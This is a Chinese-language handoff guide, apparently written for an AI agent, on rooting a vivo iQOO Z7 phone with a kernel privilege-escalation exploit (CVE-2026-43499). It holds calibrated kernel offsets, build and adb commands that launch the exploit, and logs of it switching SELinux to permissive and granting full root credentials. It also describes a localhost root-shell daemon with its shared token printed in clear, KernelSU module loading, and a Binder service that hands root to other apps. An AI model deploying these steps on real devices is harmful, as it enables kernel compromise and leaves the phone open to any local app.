# 交接文档：vivo PD2270 (iQOO Z7) 提权 + 持久化

> 给电脑版 DSH 的 agent 读。目标设备就是这台手机，通过 USB adb 操作。
> 手机上已经成功 root 过一次（证据见文末），但后来误杀了漏洞父进程导致内核 panic 自动重启，root 已丢失。本次交接目标：**用电脑重新 root，并尝试做成重启后仍然有效的持久化 root**。

## 0. 先读：三条禁忌
1. **绝对不要 kill `gl281` 进程**（漏洞父进程，跑完会一直挂着）。它持有悬空的内核 PI 引用，杀掉必内核 panic。同理别 kill `rsh`（root 守护进程）。
2. 这台机器 **bootloader 是锁的、dm-verity enforcing**（`ro.boot.verifiedbootstate=green`、`androidboot.veritymode=enforcing`、`ro.boot.flash.locked=1`）。**不要**在没有解锁的情况下直接往 `/system`、`/vendor`、`vbmeta`、`boot` 等受验证分区写东西，会开不了机。
3. 重启是清除 root 的唯一方法（凭据只在内存里）。不要试图「清理进程」，直接 `adb reboot`。

## 1. 当前状态（交接时刻）
- 设备已重启过一次，**当前无 root**；手机上的无线调试 adb 端口已不可达（重启后没起来），所以请用 **USB 数据线 + adb**。
- 手机 `/sdcard/Download/DSH-Go/ghostlock-handoff/` 就是本交接包。电脑上先 `adb pull /sdcard/Download/DSH-Go/ghostlock-handoff .` 把它拉到 PC。
- 手机开发者选项里 USB 调试是开着的（`adb_enabled=1`）；手机插到电脑后如果弹「允许 USB 调试」，在手机上点允许。
- 之前的 root 只在手机临时目录 `/data/local/tmp/` 有二进制，重启后那些文件还在，但进程没了。

## 2. 设备与固件事实（已核实）
| 项 | 值 |
|---|---|
| 型号 | vivo PD2270（iQOO Z7 / V2270A），Android 14 (SDK 34) |
| 内核 | `5.4.281-qgki-gac6c36982390`（gcc 构建 2025-02-19，aarch64） |
| 固件 | PD2270_A_14.1.10.0.W10.V000L1，安全补丁 2025-02-01 |
| SoC | Qualcomm lahaina，8 核，11.8GB RAM |
| 安全状态 | bootloader locked、verifiedboot green、verity enforcing、ro.debuggable=0 |
| SELinux | 默认 enforcing（漏洞跑完后会被改成 permissive） |
| 可用 adb 域 | `u:r:shell:s0`（uid 2000）——漏洞必须在这个域跑，普通 app 域被 SELinux 挡 perf_event_open |
| 固件包 | 手机上 `/sdcard/PD2270C_A_14.1.10.0.W10.V000L1-update-full.zip`（7.0GB 全量 OTA） |
| 内核镜像 | 本包 `fw/boot.img`（100MB，magic `ANDROID!`，已从 OTA 提取，SHA256 前 32 位 `525328bdda9bcbb006a98dacfb4f5f58`） |

## 3. 漏洞原理（一句话）
CVE-2026-43499：Linux rt_mutex PI 的 `remove_waiter()` 用了 `current` 而不是 `waiter->task` 去拿 pi_lock，导致 `rb_erase` 对越界节点做受限写。本项目用 perf 采样泄漏内核指针、用 futex PI 在信号帧 fpsimd 区域伪造 `rt_mutex_waiter`，实现 4 次受限写：
1. `selinux_state` 改成 permissive；
2. 子进程 task 的 `cred`/`real_cred` 换成 `init_cred`（uid=0 + 全能力 0x3fffffffff）；
3. 修 `init_cred` 的 uid/gid 为 0；
4. 清 task->seccomp。
然后子进程 exec 一个 root 守护进程（`rsh`，监听设备 127.0.0.1:4444），父进程留着 `for(;;)` 保持悬空引用不 panic。

### 本机内核常量（已按本机 vmlinux 反汇编校准，勿改）
```
OFF_INIT_TASK            0x28ae180
OFF_INIT_CRED            0x28bd528
OFF_SELINUX_STATE        0x2a98000
OFF_LOG_BUF              0x2aad91c
OFF_TASK_STATE           0x5a7280
OFF_FUTEX_WAIT_REQUEUE_PI 0x367324
OFF_SEL_READ_ENFORCE     0x729924
OFF_FPSIMD               0x2383f0
WAITER_FRAME_OFF         0x98
STAMP_VREG_OFF           0x48
TS_REAL_CRED             0x840   (task->real_cred)
TS_CRED                  0x848   (task->cred)
```
源码在 `src/ghostlock54_v281.c`（由上游 v6.1 改；`src/original_release/` 是原始发布版）。重新编译：
```
aarch64-linux-gnu-gcc -O2 -pthread -static -o gl281 src/ghostlock54_v281.c
gcc -O2 -static -o rsh src/rsh.c      # 交叉: aarch64-linux-gnu-gcc
```
（本包 `bin/` 里已带编译好的静态 aarch64 二进制，直接可用。）

## 4. 第一步：USB 连上
```bash
adb devices          # 应出现 <序列号>\tdevice；没有就检查线/授权弹窗
```
若显示 `unauthorized`：在手机上确认「允许 USB 调试」并勾选「一律允许」。

## 5. 第二步：一键提权
```bash
cd ghostlock-handoff
bash pc/root_now.sh
```
脚本做的事：push `bin/gl281`、`bin/rsh`、`src/root_payload.sh` 到 `/data/local/tmp/`；在 adb shell（shell 域）里 `setsid` 后台跑 `gl281`；等 `/data/local/tmp/root_ok` 出现（≤60s）；`adb forward tcp:4444 tcp:4444`；打印 root 状态。

手动等价命令：
```bash
adb push bin/gl281 /data/local/tmp/gl281
adb push bin/rsh /data/local/tmp/rsh
adb push src/root_payload.sh /data/local/tmp/root_payload.sh
adb shell 'chmod 755 /data/local/tmp/gl281 /data/local/tmp/rsh /data/local/tmp/root_payload.sh'
adb shell 'cd /data/local/tmp; setsid ./gl281 </dev/null >/data/local/tmp/exp.log 2>&1 &'
adb forward tcp:4444 tcp:4444
python3 tools/root_cmd.py 'id; getenforce; cat /proc/self/attr/current'
```

预期输出：`uid=0(root) gid=0(root)`、`Permissive`、`u:r:shell:s0`，以及 `/data/local/tmp/root_ok` 里 CapEff=0000003fffffffff。

## 6. root shell 怎么用
```bash
adb forward tcp:4444 tcp:4444     # 每次 adb 重连后要补一次
python3 tools/root_shell.py       # 交互 root shell（shell 域 uid 0）
python3 tools/root_cmd.py 'id'    # 单条
```

## 7. 持久化（本次的主要目标）
### 7.1 结论前置
锁 bootloader + dm-verity enforcing 的机器上，**只有解锁 bootloader 才能真正持久化**。已排查过的「捷径」全部不可行：
- 没有任何 `/data` 下的开机自启 root 钩子（init rc 里没有指向 /data 的 exec；`/data/adb` 是空的）。
- 自带的 `kernelsu.ko` 是给 `5.4.254-qgki-gaa96eae94d32` 编的，本机是 `5.4.281-qgki-gac6c36982390`，vermagic/ABI 不匹配，**不能**直接 insmod；就算能加载也只是内存里的，不会开机自加载（KSU late-load 仍需要 boot 镜像里的钩子）。
- 直接改 `/system` / `vbmeta` / `boot` 分区而不解锁 → verity/AVB 校验失败，可能开不了机。

### 7.2 先判断能不能解锁
```bash
adb reboot bootloader
fastboot devices
fastboot getvar unlocked 2>&1
fastboot getvar all 2>&1 | grep -iE 'unlock|secure|verity'
```
然后（**会清空全部数据，动手前让用户确认备份**）：
```bash
fastboot flashing unlock
# 或: fastboot oem unlock
```
手机屏幕会要求确认（音量键/电源键），确认后完成解锁。若返回 `unknown command` / `not support` / 厂商签名错误，说明 vivo 锁死了，**不要硬试第三方解锁工具**。

### 7.3 解锁成功后：Magisk 修补 boot.img（推荐）
本包 `fw/boot.img` 就是本机固件的 stock boot。流程（在电脑上）：
1. 装 Magisk app（官方 GitHub 最新版）到手机；
2. 把 `fw/boot.img` push 到手机（如 `/sdcard/Download/boot.img`）；
3. 打开 Magisk → 安装 → 「选择并修补一个文件」→ 选 boot.img → 得到 `magisk_patched-*.img`（在手机 Download/）；
4. `adb pull /sdcard/Download/magisk_patched-*.img .`；
5. 手机进 bootloader：`adb reboot bootloader`；
6. `fastboot flash boot magisk_patched-*.img && fastboot reboot`；
7. 开机后 Magisk 里确认 root，之后重启也一直有 root。

备选：解锁后也可以刷 KernelSU（需要按本机内核 5.4.281 重新编译或打补丁），比 Magisk 麻烦，没必要优先。

### 7.4 解锁失败时
没有持久化方案。把「每次开机跑一次」做到最省事即可：
- USB 连电脑：`bash pc/root_now.sh`（约 10 秒）；
- 或手机开无线调试后用根目录的 `root-auto.sh`（会自动扫端口）。

## 8. 排错（之前踩过的坑）
- **perf 采样节流**：本机 `perf_event_max_sample_rate=31500` 且 shell 改不了；源码里已把 `sample_period` 设 40000 并加大读循环。若日志出现 `SELinux state leak failed`，重试即可（别 kill 进程，直接等/重启）。
- **`pkill -f /data/local/tmp/gl281` 会把自己 adb shell 也杀掉**（匹配到自身 cmdline）——只用 `pkill -x gl281`，且只在重启前不需要时用。
- **漏洞父进程必须一直活着**，它 `waitpid` 子进程；payload 退出后父进程可能退出并 panic，所以 payload 是常驻的 `rsh` 守护进程。
- 调试可先跑 `gl281 --leak-only`（只泄漏，不写内核），看 `Text base`/`Selinux state` 是否正常。

## 9. 文件清单
```
HANDOFF.md              本文件
bin/gl281               漏洞 exp（静态 aarch64，已在本机验证可跑）
bin/rsh                 root 守护进程（TCP 127.0.0.1:4444，每连接给一个 root sh）
src/ghostlock54_v281.c  exp 源码（本机 5.4.281 移植版）
src/rsh.c               rsh 源码
src/root_payload.sh     子进程拿到 root 后执行的 payload
src/original_release/   上游原始发布（README + 原版 c，仅供参考）
tools/root_cmd.py       PC 端单条 root 命令
tools/root_shell.py     PC 端交互 root shell
tools/find_adb.py       手机端无线 adb 端口扫描（备用）
pc/root_now.sh          PC 端一键提权
fw/boot.img             本机固件 stock boot（Magisk 修补用）
```

## 10. 上次成功的证据（2026-11-06 20:53，重启前）
```
text_base=0xffffffeb21280000 selinux_st=0xffffffeb23d18000 write_val=0xffffffeb23d30000
SELinux write_trigger=1 enforce=1->0
Child task->cred -> init_cred
Child task->real_cred -> init_cred
[CHILD] uid=0 gid=0 euid=0 egid=0
[CHILD] CapPrm: 0000003fffffffff  CapEff: 0000003fffffffff  CapBnd: 0000003fffffffff
[CHILD] context: u:r:kernel:s0 -> u:r:shell:s0
rsh listening on 127.0.0.1:4444 uid=0
```

## 11. 2026-11-06 21:40–22:00 复测结论（USB 直连，serial 10AD7T01TR0021Y）

### 11.1 重新 root：成功（已验证两次，含重启后重跑）
- 原 `pc/root_now.sh` 依赖 WSL bash，Windows 直接跑不了；已新增 `pc/root_now.ps1` + `pc/root_now.bat`（双击即用）。
- 实测耗时约 5 秒拿到 root：`uid=0(root) gid=0(root) context=u:r:shell:s0`、`enforce: 0`、`CapEff=0000003fffffffff`、`Seccomp: 0`。
- 重复运行会检测到已有 `gl281` 并 `exit 3`（不会误杀父进程，符合禁忌 1）。

### 11.2 解锁 bootloader：实测不可行，不要再试
看起来可解锁，实际命令全被 bootloader 拒绝：
```
fastboot flashing get_unlock_ability   -> 1        # AOSP 变量，不代表真能解锁
fastboot flashing unlock               -> FAILED (remote: 'unknown command')
fastboot flashing unlock_critical      -> FAILED (remote: 'unknown command')
fastboot oem unlock                    -> FAILED (remote: 'unknown command')
fastboot oem unlock_vivo|unlock-go|bbk_unlock|deep-test|...  -> 全部 unknown command
fastboot oem device-info               -> OK: Device unlocked: false / Verity mode: true
fastboot getvar unlocked               -> unlocked: no
```
属性侧也是同理：`sys.oem_unlock_allowed=1`、`ro.oem_unlock_supported=1`，但 bootloader 命令集是 vivo 定制白名单，**没有解锁入口**（本机 `/dev/block/by-name` 有 `vbmeta_oem`/`vbmeta_vgc`，fastboot 变量见 `pc/fastboot-getvar-all-2026-11-06.txt`）。
结论：iQOO Z7（PD2270）不在 vivo「深度测试」支持范围，EDL 需要签名 firehose，均不可行——按 7.4 处理。

### 11.3 持久化结论（不变）
`ro.boot.flash.locked=1`、`ro.boot.verifiedbootstate=green`、`ro.boot.veritymode=enforcing` 三条都在，boot/vbmeta/system 都写不了 → 重启必掉 root。
当前上限：**每次开机双击 `pc/root_now.bat`，约 5–10 秒拿到 root**，之后 `python tools/root_cmd.py '...'` 或 `tools/root_shell.py` 使用。

### 11.4 本次新增/变更文件
```
pc/root_now.ps1                     Windows 一键提权（UTF-8 BOM，PS 5.1 可直接跑）
pc/root_now.bat                     双击入口（chcp 65001 + pause）
pc/fastboot-getvar-all-2026-11-06.txt  本机 fastboot 变量快照（解锁不可行的证据）
```

> 附加事实：从 bootloader `fastboot reboot` 回到 adb 可用约 95 秒；重启后 `adb forward` 需要重新执行（脚本已自动处理）。

## 12. 2026-11-06 22:05 追加：手机端（无线调试）路径实测可用

根因修正：无线调试 adbd 不是「永远起不来」，而是**开机后要等一段时间**；本次实测在设备正常运行时 `adb connect 127.0.0.1:43439` 直接成功（端口每次不同）。

实测（在手机 DSH 的 Proot 里跑，不经过电脑）：
```
$ adb devices
127.0.0.1:43439  device
$ adb -s 127.0.0.1:43439 forward tcp:4455 tcp:4444
$ python3 tools/root_cmd.py 'id; getenforce'
uid=0(root) gid=0(root) context=u:r:shell:s0
Permissive
```
说明：电脑端 root 成功后，手机端同样能通过无线 adb 拿到同一个 root 通道（`adb forward tcp:4455 tcp:4444`），root shell 工具通用。

### 12.1 手机端重跑脚本（本次新增）
`root_auto.sh`：给手机 DSH 用的「重新提权」脚本，不需要电脑。
```bash
bash /sdcard/ghostlock-handoff/root_auto.sh          # 自动找端口，最多等 2 分钟
bash /sdcard/ghostlock-handoff/root_auto.sh 43439    # 指定端口
bash /sdcard/ghostlock-handoff/root_auto.sh && python3 /sdcard/ghostlock-handoff/tools/root_shell.py 4455
```
注意：包内 tools/root_cmd.py、root_shell.py 是 PC 版（默认端口 4444），手机端必须显式传端口 **4455**。
逻辑：先检查 root 通道（`127.0.0.1:4455` 连 4444）→ 没有就 `find_adb.py` 扫描本机无线 adb 端口（20 次 × 5 秒）→ push 三个文件 → setsid 跑 `gl281` → 等 `root_ok` → 重建 forward → 打印状态。**不会 kill gl281**，检测到残留父进程会 exit 3 提示重启。

### 12.2 两条路径怎么选
| 场景 | 用哪个 |
|---|---|
| 手机重启后身边有电脑 | `pc/root_now.bat`（双击，最稳，约 5–10 秒） |
| 手机重启后只有手机（无线调试已开） | `bash root_auto.sh` |

仍未验证：**重启后无线调试需要多久才可连**（本次是在设备已运行一段时间后测的）。如果开机 2 分钟内 `root_auto.sh` 找不到端口，先打开一次 设置→开发者选项→无线调试 再跑，或插电脑。

### 12.3 实测记录（本次）
- root 已存在时：`root_auto.sh` 直接输出 `[+] root 已经在` 并 exit 0（已测通过）。
- 未 root 的「push + 跑 gl281」分支本机未实测（需重启后才算真正测试；电脑端 .bat 已实测可用）。
- 修过的坑：包内 tools 是 PC 版（默认端口 4444），手机端检查必须显式传 4455；uid 解析改用标记 `__U__` 防提示符干扰。

## 13. 手机端「提权助手」插件（dsh-go 原生界面）

已安装本地插件 `local-root-now`（目录 `/root/.dsh/dsh-go/plugins/local-root-now`，用 `dsh plugin --profile web add` 装进 dsh-go）。

作用：在 DSH Go 的对话界面里提供
- **状态条**（输入框上方）：`root 在线` / `未 root · 可一键提权` / `未 root · 等无线调试`，每 20 秒探测一次；
- **胶囊「一键提权」**：点一下就在后台跑 `/sdcard/ghostlock-handoff/root_auto.sh`，约 10 秒出结果；
- **面板「root 状态」**（对话详情 → 插件 / 全部功能）：显示 root 通道、无线调试、自动提权开关；
- **自动提权开关**：开启后，App/引擎在跑、无线调试可连、且当前不是 root 时，自动跑一次 `root_auto.sh`（10 分钟冷却，避免连发）。

原理：root shell（`rsh`）监听设备 `127.0.0.1:4444`，Proot 里可直接 TCP 连（不需要 adb forward）→ 状态探测很轻；没 root 时才走 adb 推送 + 跑 `gl281`。

注意：插件是新装的，**要重启一次引擎/App 才会加载**（设置 → 引擎 → 重启引擎）。重启后自动提权默认关闭，需要到面板里打开一次。

## 14. root 通道鉴权（token）与「Root 管理器」App

### 14.1 为什么要加
原来 rsh 监听 127.0.0.1:4444 且无任何验证：SELinux 是 Permissive，设备上任何一个 App 都能连上去拿到 uid=0 的 shell（危险）。现在 rsh 必须先通过 token 握手，否则直接 DENY 并记日志：

- 客户端连上 → 服务端发 AUTH? 横幅 → 客户端发 AUTH <token> → 服务端回 OK → 之后才是 shell。
- token：7f3d9a0c5e21b846d0af13c9e7b25461（写在 src/rsh.c 的 RSH_TOKEN，可用 rsh <端口> <token> 覆盖）。
- 被拒绝的连接记在设备 /data/local/tmp/rsh_denied.log（时间 + 原因）。
- 新二进制：bin/rsh（787KB，静态 aarch64）；源码：src/rsh.c。

已同步更新的客户端：
- tools/root_cmd.py、tools/root_shell.py（PC/手机通用，支持 RSH_TOKEN 环境变量覆盖）
- 手机端「提权助手」插件（/root/.dsh/dsh-go/plugins/local-root-now，probeRoot 已带握手）
- 「Root 管理器」App（见 14.3）

root_auto.sh / pc/root_now.* 不用改：它们只负责推送与启动，鉴权在工具脚本里。

### 14.2 取舍（要知道的）
token 是共享密钥，写在 App、脚本、插件里。能读 /sdcard 的 App 理论上能从脚本里拿到 token，所以它挡住的是「随便扫端口就拿到 root」的通用恶意软件，挡不住专门针对这台机器逆向的攻击者。要彻底解决得换成本地 unix socket + 文件权限，但 /data/local/tmp 权限模型和现有流程都要重做，暂不做。

### 14.3 「Root 管理器」App v2
- 安装包：/sdcard/Download/DSH-Go/rootmgr.apk（包名 com.dsh.rootmgr，debug 签名，可覆盖安装）
- 已带 token 握手（连不上/令牌不对会提示重新提权）
- 新增「应用」页：默认只列第三方应用，右上角「含系统」切换全部；
  - 点一行可：打开 / 强制停止 / 停用 / 启用 / 卸载(仅当前用户) / 复制包名
  - 实测：停用 com.android.egg → pm list packages -d 能看到；再启用恢复
- 构建：/root/workspace/rootmgr/build.sh（arm64 上用 Termux 版 aapt2 + 官方 d8/apksigner，全自动）

### 14.4 切换记录（2026-11-06 23:45）
- 旧无鉴权 rsh 已停（PID 20360），新鉴权 rsh 以 PID 28711 跑在 4444；gl281 全程未动。
- 验证：token 正确 → uid=0；token 错误 → DENY + 日志；root_auto.sh 输出「root 已经在」；root_cmd.py / root_shell.py 均可用。
- 临时测试端口 4446 的实例已关闭。

## 15. root 白名单（按包名授权其它 App 用 root）

### 15.1 解决什么
token 鉴权挡的是「扫端口」，但 token 写在 App/脚本里，能读 /sdcard 的 App 理论上能拿到。现在加了第二道闸：Root 管理器对外提供一个 **Binder 服务**，调用方的身份由系统提供（`Binder.getCallingUid()` → `PackageManager.getPackagesForUid()` 得到包名），**无法伪造**；只有出现在白名单里的包才会被执行命令。默认白名单只有 Root 管理器自己。

### 15.2 服务协议（不需要 AIDL）
绑定：`bindService(new Intent().setClassName("com.dsh.rootmgr", "com.dsh.rootmgr.RootService"), conn, BIND_AUTO_CREATE)`

| transaction code | 名称 | 请求 | 回复 |
|---|---|---|---|
| 1 | TX_EXEC | `data.writeString(cmd)` | `reply: writeInt(status), writeString(output)` |
| 2 | TX_PING | 无（写个空串即可） | `reply: writeInt(0), writeString("uid=.. pkg=.. allowed=..")` |

status：0=OK，1=DENY（不在白名单，命令不会执行），2=ERROR。

示例（完整可编译版本见 `clients/rootcli/src/com/dsh/rootcli/MainActivity.java`，APK 见 `clients/rootcli.apk`）：

```java
Parcel d = Parcel.obtain(), r = Parcel.obtain();
d.writeString("id");
binder.transact(1, d, r, 0);
r.setDataPosition(0);
int status = r.readInt();
String out = r.readString();
```

客户端 Android 14 上要能看到本 App，需要在自己的 manifest 里加：

```xml
<queries>
    <package android:name="com.dsh.rootmgr" />
</queries>
```

### 15.3 怎么用
- 打开 Root 管理器 → 点「白名单」→ 默认只列第三方，右上角「含系统」看全部；点一行在「允许/未允许」间切换，立即生效（保存在 SharedPreferences）。
- 白名单外的调用返回 DENY，命令根本不会送到 root 通道。
- App 版本：本次构建 29326 字节（v3），安装包 `/sdcard/Download/DSH-Go/rootmgr.apk`。

### 15.4 实测记录（2026-11-07 00:18）
1. 未授权时（com.dsh.rootcli，uid=10281）：`ping` 返回 `allowed=false`；`exec id; getenforce` 返回 `status=1` 与 `DENY: uid=10281 pkg=com.dsh.rootcli 不在 root 白名单里`。
2. 在「白名单」页允许后：`ping` 返回 `allowed=true`；`exec` 返回 `status=0`，输出 `uid=0(root) ... context=u:r:shell:s0` + `Permissive`。
3. 取消允许后再试：`allowed=false`，恢复 DENY。
4. 测试客户端已从手机卸载，源码与 APK 留在 `clients/`，需要时可重现。

### 15.5 尚未覆盖的点
- Root 管理器自己的命令输入走的是 token 直连（在本 App 进程内），不经过白名单；白名单只约束**其它 App**。
- 服务在 App 的主线程外（Binder 线程）同步执行命令，单次最长约 20 秒；没有做排队/并发限制，正常使用无感。
- 仍然不解决「能读 /sdcard 的 App 拿到 token」的问题（那是 token 方案本身的取舍）；白名单是额外一层按包名的授权，二者同时生效。

### 15.6 修复：第三方应用只显示 1 个（2026-11-07 00:24）
原因：Android 11+ 的**包可见性过滤**（package visibility）。App targetSdk 34 且没有声明 `QUERY_ALL_PACKAGES` 时，`PackageManager.getInstalledApplications()` 只返回「可见」的包——自己的包 + 系统包的一部分，用户安装的第三方应用（微信、支付宝、DSH 自己等）全被过滤掉，所以只剩 Root 管理器 1 个。

修复：在 AndroidManifest.xml 里加：

```xml
<uses-permission android:name="android.permission.QUERY_ALL_PACKAGES" />
```

（这台机器是侧载安装，没有 Play 商店的用途审核问题；这类 root/系统工具本来就该申请这个权限。）

修复后实测：应用页「第三方应用 47 个」，与 `adb shell pm list packages -3` 的 47 一致；含系统时全部 423 个（376 系统 + 47 第三方），与 `pm list packages` 一致。之前显示的「全部 334 个」也是被过滤过的数字。

## 16. 应用/白名单搜索（2026-11-07 01:22）

### 16.1 用法
「应用」页和「白名单」页顶部各有一个搜索框，输入即过滤，支持：

- 按**应用名**搜索（中文/英文都行，如 微信、chat）
- 按**包名**搜索（片断即可，如 tencent → 微信 + QQ、weishu → KernelSU）
- 标题会显示匹配数，如「第三方应用 46 个 · 匹配 2」「root 白名单 2 个 · 匹配 1」；清空搜索框恢复完整列表
- 过滤状态下点白名单行照样能授权/取消，标题的匹配数会跟着更新

### 16.2 实现
- MainActivity 里 appPage / wlPage 各加一个 EditText（hint「搜索应用名或包名」）+ TextWatcher，输入变化即 render 列表
- 加载结果缓存在 lastAppList / lastWlList，搜索时只重渲染，不重新查询 PackageManager
- AppEntry.matches(q)：先转小写，再 label.contains(q) || pkg.contains(q)
- 应用名为空时回退显示包名（个别应用 loadLabel 返回空串）
- renderApps / renderWhitelist 先按 showSystem / wlShowSystem 过滤，再按查询过滤；updateWlHeader 里也带上匹配数，所以授权后标题不会丢掉「· 匹配 N」

## 17. 手机端一键越狱（提权 + KSU 加载，2026-11-07 18:40）

### 17.1 新增文件
- `/sdcard/ghostlock-handoff/ksu/`：ksu_one.ko（7.2MB）、t41.sh、ksuadmin、assu（从电脑端 `Documents/ghostlock-handoff/` 拷来）
- `/sdcard/ghostlock-handoff/ksu_auto.sh`：手机端全流程脚本，用法 `bash /sdcard/ghostlock-handoff/ksu_auto.sh`

### 17.2 ksu_auto.sh 流程
1. 找无线 adb（`adb devices` 命中 127.0.0.1:port device；没有则跑 tools/find_adb.py 扫端口）
2. 检查 root 通道（adb forward 4455→4444 + tools/root_cmd.py，标记 `__U__0__`）；不通就执行 root_auto.sh
3. push ksu_one.ko / t41.sh / ksuadmin / assu 到 /data/local/tmp，chmod 755，sync
4. 通过 root 通道执行 `sh /data/local/tmp/t41.sh`（脚本内：kptr_restrict=0、取 kallsyms_lookup_name、`insmod ksu_one.ko kln=0x.. level=3 permissive=1 skiprules=1 allow_shell=1`）
5. `am force-stop / am start` 重启 KernelSU 管理器，`/system/bin/su -c id` 验证；成功打印 `KSU_OK`（失败 `KSU_FAIL`，缺少文件退出码 4，无线调试不可用退出码 2）

### 17.3 提权助手插件（dsh-go 原生插件 local-root-now）改动
- 状态条文案三态：`root · KSU 已加载` / `root 在线` / `未 root · 可一键提权` / `未 root · 等无线调试`
- 输入框上方胶囊改名「提权+KSU」，点击走 ksu_auto.sh（已 root 但无 KSU 时只补加载）
- 面板：root 通道、无线调试、KSU 模块（Live · su 可用）、su 命令、自动模式；按钮「一键越狱」「仅提权」「切换自动」「刷新」
- 自动模式：开启后状态条每 20 秒探测，未 root 或有 root 但 KSU 未加载时自动跑 ksu_auto.sh（10 分钟限频）
- 插件代码改了要重启 dsh-go 引擎（App 重启）才生效；重启后 state.json 里 auto 默认关闭，需要在面板里打开一次
- 检查：`node /root/.dsh/skills/dsh-go-plugin/kit/bin/check.mjs /root/.dsh/dsh-go/plugins/local-root-now --load` 全过（胶囊 1 · 状态条 1 · 面板 1）

### 17.4 前置条件与限制
- 需要**无线调试处于打开状态**（开发者选项），否则插件只能提示「等无线调试」
- 重启后 root 与 KSU 都失效，重跑一次一键越狱即可；KSU 授权不跨重启（late-load 特性）
- 铁律不变：不要 kill gl281/rsh，不要 rmmod kernelsu；唯一清理方式是重启

## 18. KSU su 自启 root 通道（2026-11-07 19:30，不需要 adb / 无线调试）

### 18.1 背景
手机没开无线调试、也没有 WLAN 时，旧路径（root_auto.sh / find_adb.py）完全没法用：
adbd 没起来就没有任何能从 proot 里拿 root 的入口。但此时 KernelSU 的**越狱模式**可能还活着，
它给「DSH Go」（io.github.ccch1mneeyyy.dsh_app）和 Termux 授权了 root —— 也就是说手机本身有 su，
只是 proot 里用不了（/system/bin/su 在 proot 命名空间里 stat 得到、open/exec 全报 ENOENT）。

### 18.2 方案：由 Root 管理器 App 用 su 拉起 rsh
Android App 进程（非 proot）可以正常 `Runtime.exec("su", "-c", ...)`，KSU 弹授权后以 uid=0 执行。
Root 管理器（com.dsh.rootmgr）v3 起带 **「启动通道」** 按钮：

```
su -c '
  mkdir -p /data/local/tmp
  cp /sdcard/ghostlock-handoff/bin/rsh /data/local/tmp/rsh
  chmod 755 /data/local/tmp/rsh
  (setsid /data/local/tmp/rsh >/data/local/tmp/rsh.log 2>&1 &)
  sleep 1; ls -l /data/local/tmp/rsh; tail -3 /data/local/tmp/rsh.log
'
```

- 代码：src/com/dsh/rootmgr/RootBootstrap.java（20 秒超时、双线程读输出）。
- MainActivity：quick 行新增「启动通道」；**启动 App 时若 root 通道离线会自动试一次**（autoBootstrapped 标志，只试一次）。
- 首次会弹 KernelSU 授权框（Root 管理器不在允许列表里的话先允许一次；也可以在 KernelSU 的超级用户里提前加）。

### 18.3 实测（2026-11-07 19:30）
- 造故障：`pkill -x rsh` → 4444 变 connection refused（exit 111）。
- 打开 Root 管理器 → 自动跑 su 启动通道 → 4444 恢复，`uid=0(root) context=u:r:shell:s0`、Permissive。
- ksu_auto.sh 走 root 通道：`src/1/4 检查 root 通道 → root 通道已在（direct 127.0.0.1:4444，不需要 adb）`、
  `3/4 insmod ... File exists`（模块已在）、`4/4 KSU_OK`。
- 结论：**无 adb / 无无线调试 / 无 WLAN 也能拿回 root**，路径 = 开 Root 管理器（自动或点「启动通道」）。

### 18.4 改了哪些东西
- /root/workspace/rootmgr/src/com/dsh/rootmgr/RootBootstrap.java（新增）
- MainActivity.java：quick 按钮「启动通道」、bootstrapRoot()、离线自动尝试一次、离线文案
- 重新构建 APK（33422B，debug 签名同前），已装到手机；/sdcard/Download/DSH-Go/rootmgr.apk 同步更新
- 「提权助手」插件（local-root-now）：root 离线且无 adb 时状态条改为「未 root · 打开「Root 管理器」」；
  胶囊/面板的提示改成引导去开 Root 管理器；扫描无线端口的旧提示只在确实在扫描时出现。插件改动要重启 dsh-go 引擎才生效。

### 18.5 注意
- 安装 APK 会被 vivo 账号密码验证拦住（文件管理 → 安装 → 需要 vivo 账号密码），无法用 MCP 代填，只能用户手动过一次。
- 首次安装完成后，Root 管理器打开即自动起通道；以后每次重启手机，**只要 KSU 越狱模式还在**，打开一次 Root 管理器即可。
- KSU 越狱模式本身不跨重启（除非重新加载），所以完整恢复顺序是：加载 KSU（有 adb 时 ksu_auto.sh / 无 adb 时电脑端 ksu_now.ps1）→ 打开 Root 管理器起 rsh。
- 依旧不要 kill gl281（本机现在没有 gl281 在跑，root 由 KSU 提供，killing 无风险）。
## 19. 2026-11-14 17:17 独立 App「提权助手」（com.dsh.roothelper）

把原来的 dsh-go 插件能力做成独立安卓应用，并加入 Shizuku（无线调试）提权链路。

- 源码：`/root/workspace/roothelper`；APK：`/sdcard/Download/DSH-Go/roothelper.apk`（约 750 KB，debug 签名，v1.0）
- 界面：状态卡（root 通道 / 提权方式 / KSU 模块 / rsh 进程 / Shizuku）、一键提权、越狱模式、验证 / 刷新 / 清屏、打开 App 自动恢复开关、实时日志
- 提权链：root 通道在线则直接用；离线先试 KernelSU 的 su 启动 rsh；仍离线且 Shizuku 在运行并已授权时，用 Shizuku（uid 2000，等同无线调试 adb shell）把内置的 gl281 / rsh / root_payload.sh 拷到 /data/local/tmp 执行 gl281，等待 root_ok 后通道恢复。
- Shizuku 集成：内嵌 Shizuku API 13.0（api / provider / shared / aidl 四个 AAR），manifest 声明 ShizukuProvider（authority `com.dsh.roothelper.shizuku`）与权限 `moe.shizuku.manager.permission.API_V23`。启动 Shizuku 用：
  `adb shell <shizuku apk 同目录>/lib/arm64/libshizuku.so --apk=<base.apk>`
- 实测（17:15–17:17）：点 Shizuku 行 →「始终允许」→ 一键提权走 Shizuku 跑 gl281 成功，root 通道 127.0.0.1:4444 恢复（uid=0、Permissive）；越狱模式加载 kernelsu 模块（/proc/modules 显示 Live，su 可用）；验证返回 uid=0(root)、kernelsu Live。
- 注意：Shizuku 每次手机重启要重新用无线调试启动一次；重启后内核模块会丢，顺序是先起 Shizuku（或电脑/DSH 重新提权），再在 App 里点一键提权。dsh-go 插件 local-root-now 保留，两者共用同一个 root 通道。
- 构建：`cd /root/workspace/roothelper && bash build.sh`（JDK 17；zipalign 用 apt 的 /usr/bin/zipalign；aapt2 用 termux 版；d8 用 build-tools jar）。
- v1.2（2026-11-14 18:41）：把 KSU 四个文件（ksu_one.ko / t41.sh / ksuadmin / assu）也打进 APK（assets/ksu），越狱模式不再依赖 /sdcard 路径；界面底部加「DSH 制作 · 完全免费 · 禁止二改商用」声明（点开有关于弹窗）。APK 同时在 /sdcard/Download/roothelper.apk 和 /sdcard/Download/DSH-Go/roothelper.apk，versionCode=3。
## 20. 2026-11-14 20:10 SELinux 策略注入修复（u:r:ksu:s0，Enforcing）

### 结果
- `su` 拿到 **u:r:ksu:s0**，`getenforce` = **Enforcing**
- root 通道、KSU 模块、App 全部正常
